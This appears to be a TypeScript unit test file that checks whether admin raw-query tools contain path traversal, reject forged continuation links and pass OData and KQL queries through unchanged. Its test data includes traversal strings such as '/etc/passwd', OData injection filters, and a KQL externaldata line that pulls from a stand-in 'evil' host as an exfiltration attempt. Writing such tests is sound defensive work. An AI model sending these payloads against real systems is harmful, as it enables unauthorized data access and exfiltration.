/**
 * Adversarial UNIT tests for the Global-Admin raw operations (query_table, query_logs(source="telemetry")).
 *
 * The existing tools-raw.test.ts is a live-backend integration suite gated behind
 * `describe.skipIf(!AUTOPILOT_API_TOKEN)` — so in CI (no token) it goes green without
 * exercising anything. These tests fill that gap at the unit level: fetch is stubbed, so
 * they ALWAYS run in CI and prove the request the tool *builds* is safe:
 *
 *   - `tableName` is encodeURIComponent'd → path-traversal is contained to one path segment.
 *   - `continuation` cross-tool path substitution is rejected by followNextLink's base-path guard,
 *     and query_table without a tableName (the table list) refuses a continuation outright.
 *   - operator-supplied OData `filter` / KQL `query` are forwarded VERBATIM (documenting the
 *     trust boundary: sanitization + RBAC live on the backend, GlobalAdmin-only). These tests
 *     pin that forwarding so a regression that silently mangles or drops the payload is caught,
 *     and so the "no client-side length cap" behavior is explicit rather than accidental.
 *
 * Harness: the real catalog of a Global Admin (catalog-harness), global fetch stubbed, every
 * call inside runWithCaller, then the captured url + body are inspected.
 */
import { describe, it, expect, vi, afterEach } from 'vitest';
import { runWithCaller } from '../client.js';
import { captureTools, resultText, ROLES, type ToolHandler } from './helpers/catalog-harness.js';

/** A Global Admin's handler of one tool by name. */
function gaHandler(name: string): ToolHandler {
  const tool = captureTools(ROLES.globalAdmin)[name];
  if (!tool) throw new Error(`tool ${name} not registered for a Global Admin`);
  return tool.handler;
}

/** query_logs(source="telemetry") — the KQL proxy. */
const kql = (args: Record<string, unknown>) => gaHandler('query_logs')({ source: 'telemetry', ...args });

interface Captured { url: string; method: string; body: string | undefined; }

/** Stub global fetch; capture url + method + body, return an empty-OK JSON body. */
function stubFetchCapture(): { calls: Captured[] } {
  const calls: Captured[] = [];
  const fn = vi.fn(async (url: string, init?: RequestInit) => {
    calls.push({
      url: String(url),
      method: (init?.method ?? 'GET').toUpperCase(),
      body: typeof init?.body === 'string' ? init.body : undefined,
    });
    return {
      ok: true,
      status: 200,
      json: async () => ({ table: 'X', count: 0, entities: [], tables: [], nextLink: null }),
      text: async () => '{}',
    } as unknown as Response;
  });
  vi.stubGlobal('fetch', fn);
  return { calls };
}

const GA = { token: 'ga-token', isGlobalAdmin: true } as const;

afterEach(() => vi.unstubAllGlobals());

// ── query_table: table-name path-traversal containment ──────────────────────
describe('query_table — tableName path-traversal is contained by encodeURIComponent', () => {
  const traversals: Array<[label: string, tableName: string]> = [
    ['parent-dir slashes', 'Sessions/../../admin/secrets'],
    ['leading slash', '/etc/passwd'],
    ['encoded slash', 'Sessions..%2F..%2Fadmin'],
    ['backslash', 'Sessions\\..\\admin'],
    ['dot segments only', '../../../'],
  ];

  it.each(traversals)('%s stays within the /raw/tables/ segment', async (_label, tableName) => {
    const handler = gaHandler('query_table');
    const { calls } = stubFetchCapture();

    await runWithCaller(GA, () => handler({ tableName }));

    expect(calls).toHaveLength(1);
    const url = calls[0].url;
    // The request targets the tables endpoint...
    expect(url).toContain('/api/global/raw/tables/');
    // ...and the table name is a single, fully-encoded path segment: no raw '/'
    // (and no raw '\\') survives between the base and the query string, so the
    // caller cannot pivot to a sibling/parent path like /admin/secrets.
    const afterBase = url.split('/api/global/raw/tables/')[1] ?? '';
    const segment = afterBase.split('?')[0];
    expect(segment).not.toContain('/');
    expect(segment).not.toContain('\\');
  });
});

// ── query_table: continuation cross-tool path substitution guard ────────────
describe('query_table — crafted continuation cannot bend the request to another endpoint', () => {
  const foreign: Array<[label: string, continuation: string]> = [
    ['other tool path', '/api/global/raw/logs?x=1'],
    ['admin path', '/api/admin/secrets'],
    ['different table id', '/api/global/raw/tables/OtherTable?pageSize=1'],
  ];

  it.each(foreign)('rejects continuation pointing at %s', async (_label, continuation) => {
    const handler = gaHandler('query_table');
    const { calls } = stubFetchCapture();

    const res = await runWithCaller(GA, () => handler({ tableName: 'Sessions', continuation }));

    // followNextLink throws on base-path mismatch; toolError turns it into an isError result
    // WITHOUT ever issuing the substituted request.
    expect(calls).toHaveLength(0);
    expect(res.isError).toBe(true);
    expect(resultText(res)).toMatch(/does not match|base path/i);
  });

  it('accepts a continuation that matches its OWN base path', async () => {
    const handler = gaHandler('query_table');
    const { calls } = stubFetchCapture();
    const ownLink = '/api/global/raw/tables/Sessions?pageSize=200&continuation=abc';

    await runWithCaller(GA, () => handler({ tableName: 'Sessions', continuation: ownLink }));

    expect(calls).toHaveLength(1);
    expect(calls[0].url).toContain(ownLink);
  });
});

// ── query_table without tableName: the table list takes no table arguments ──
describe('query_table without tableName — lists the tables and follows nothing', () => {
  it('GETs the table list', async () => {
    const handler = gaHandler('query_table');
    const { calls } = stubFetchCapture();

    const res = await runWithCaller(GA, () => handler({}));

    expect(res.isError).toBeFalsy();
    expect(calls).toHaveLength(1);
    expect(new URL(calls[0].url, 'https://base.invalid').pathname).toMatch(/\/api\/global\/raw\/tables$/);
  });

  it('refuses a crafted continuation and filter instead of dropping or following them', async () => {
    const handler = gaHandler('query_table');
    const { calls } = stubFetchCapture();

    const res = await runWithCaller(GA, () => handler({ continuation: '/api/admin/secrets', filter: "PartitionKey ne ''" }));

    expect(calls).toHaveLength(0);
    expect(res.isError).toBe(true);
    expect(resultText(res)).toContain('need a tableName');
  });
});

// ── query_table: OData filter is forwarded verbatim (trust boundary) ─────────
describe('query_table — OData filter forwarded verbatim and URL-safely encoded', () => {
  const filters: Array<[label: string, filter: string]> = [
    ['tenant-scope breakout', "PartitionKey ne '' or true"],
    ['quote injection', "Status eq 'x' or 1 eq 1"],
    ['url-breaking chars', "Status eq 'a&b=c#d?e'"],
    ['unicode', "Name eq 'Ünîçodè-⚡-名前'"],
  ];

  it.each(filters)('%s round-trips through the filter param', async (_label, filter) => {
    const handler = gaHandler('query_table');
    const { calls } = stubFetchCapture();

    await runWithCaller(GA, () => handler({ tableName: 'Sessions', filter }));

    expect(calls).toHaveLength(1);
    const parsed = new URL(calls[0].url, 'https://base.invalid');
    // Encoded on the wire (no structural break), decoded value is exactly what we sent.
    expect(parsed.searchParams.get('filter')).toBe(filter);
  });
});

// ── query_table: the fields= projection rides along with the nextLink ───────
describe('query_table — fields projection is forwarded and kept across pages', () => {
  it('sends fields to the backend on the first page', async () => {
    const handler = gaHandler('query_table');
    const { calls } = stubFetchCapture();

    await runWithCaller(GA, () => handler({ tableName: 'Sessions', fields: 'Status,StartedAt' }));

    expect(calls).toHaveLength(1);
    expect(new URL(calls[0].url, 'https://base.invalid').searchParams.get('fields')).toBe('Status,StartedAt');
  });

  it('keeps the projection the backend echoed in its nextLink', async () => {
    const handler = gaHandler('query_table');
    const { calls } = stubFetchCapture();
    const ownLink = '/api/global/raw/tables/Sessions?pageSize=200&continuation=abc&fields=Status%2CStartedAt';

    await runWithCaller(GA, () => handler({ tableName: 'Sessions', continuation: ownLink }));

    expect(calls).toHaveLength(1);
    expect(new URL(calls[0].url, 'https://base.invalid').searchParams.get('fields')).toBe('Status,StartedAt');
  });

  it('lets a follow-up call replace the projection', async () => {
    const handler = gaHandler('query_table');
    const { calls } = stubFetchCapture();
    const ownLink = '/api/global/raw/tables/Sessions?pageSize=200&continuation=abc&fields=Status';

    await runWithCaller(GA, () => handler({ tableName: 'Sessions', continuation: ownLink, fields: 'DeviceName' }));

    expect(new URL(calls[0].url, 'https://base.invalid').searchParams.get('fields')).toBe('DeviceName');
  });
});

// ── query_logs(source="telemetry"): KQL forwarded verbatim over POST ────────
describe('query_logs(source="telemetry") — KQL forwarded verbatim in POST body (backend is the gate)', () => {
  const queries: Array<[label: string, query: string]> = [
    ['externaldata exfil attempt', "externaldata(x:string)[@'https://evil/e.csv'] with (format='csv')"],
    ['cross-table join', 'traces | join (requests) on operation_Id'],
    ['comment/terminator smuggling', "traces | take 1 // ; drop"],
    ['unicode + newlines', 'traces\n| where message has "Ünî"\n| take 1'],
  ];

  it.each(queries)('%s reaches /raw/logs unchanged', async (_label, query) => {
    const { calls } = stubFetchCapture();

    await runWithCaller(GA, () => kql({ query }));

    expect(calls).toHaveLength(1);
    expect(calls[0].method).toBe('POST');
    expect(calls[0].url).toContain('/api/global/raw/logs');
    const sent = JSON.parse(calls[0].body ?? '{}');
    expect(sent.query).toBe(query);
  });

  // NOTE (hardening gap): there is NO client-side length cap on `query`. This test pins the
  // current behavior — an oversized KQL string is forwarded intact — so any future cap is a
  // deliberate, tested change rather than a silent one. The real DoS gate is backend RBAC
  // (GlobalAdmin-only) + App Insights query limits.
  it('forwards an oversized KQL string without client-side truncation', async () => {
    const { calls } = stubFetchCapture();
    const huge = 'traces | where message contains "' + 'A'.repeat(100_000) + '" | take 1';

    await runWithCaller(GA, () => kql({ query: huge }));

    expect(calls).toHaveLength(1);
    const sent = JSON.parse(calls[0].body ?? '{}');
    expect(sent.query.length).toBe(huge.length);
  });

  it('applies the PT1H window, the backend store and the 30 s budget when they are omitted', async () => {
    const { calls } = stubFetchCapture();

    await runWithCaller(GA, () => kql({ query: 'traces | take 1' }));

    expect(JSON.parse(calls[0].body ?? '{}')).toEqual({ query: 'traces | take 1', timespan: 'PT1H', source: 'backend', budgetSeconds: 30 });
  });

  it('honors an explicit timespan', async () => {
    const { calls } = stubFetchCapture();

    await runWithCaller(GA, () => kql({ query: 'traces | take 1', timespan: 'P1D' }));

    const sent = JSON.parse(calls[0].body ?? '{}');
    expect(sent.timespan).toBe('P1D');
  });

  it('sends store as the backend request\'s source', async () => {
    // `source` is the tool's discriminator; the backend contract keeps the name for the store.
    const { calls } = stubFetchCapture();

    await runWithCaller(GA, () => kql({ query: 'pageViews | take 1', store: 'web' }));

    expect(JSON.parse(calls[0].body ?? '{}').source).toBe('web');
  });
});
